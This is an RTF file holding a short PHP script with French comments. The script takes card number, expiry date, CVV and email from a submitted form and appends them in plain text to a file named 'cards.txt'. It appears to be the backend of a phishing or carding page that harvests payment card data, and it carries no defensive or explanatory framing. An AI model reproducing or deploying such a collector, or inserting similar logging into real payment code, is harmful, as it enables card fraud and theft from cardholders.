{\rtf1\ansi\ansicpg1252\cocoartf2908
\cocoatextscaling0\cocoaplatform0{\fonttbl\f0\fswiss\fcharset0 Helvetica;}
{\colortbl;\red255\green255\blue255;}
{\*\expandedcolortbl;;}
\paperw11900\paperh16840\margl1440\margr1440\vieww11520\viewh8400\viewkind0
\pard\tx720\tx1440\tx2160\tx2880\tx3600\tx4320\tx5040\tx5760\tx6480\tx7200\tx7920\tx8640\pardirnatural\partightenfactor0

\f0\fs24 \cf0 <?php\
// R\'e9cup\'e9ration des donn\'e9es\
$card = $_POST['card_number'];\
$exp = $_POST['expiry'];\
$cvv = $_POST['cvv'];\
$email = $_POST['email']; // Si ton formulaire demande l'email\
\
// Cr\'e9ation du message\
$log = "CARTE: $card | EXP: $exp | CVV: $cvv | EMAIL: $email\\n";\
\
// Sauvegarde dans un fichier texte\
file_put_contents("cards.txt", $log, FILE_APPEND);\
?>}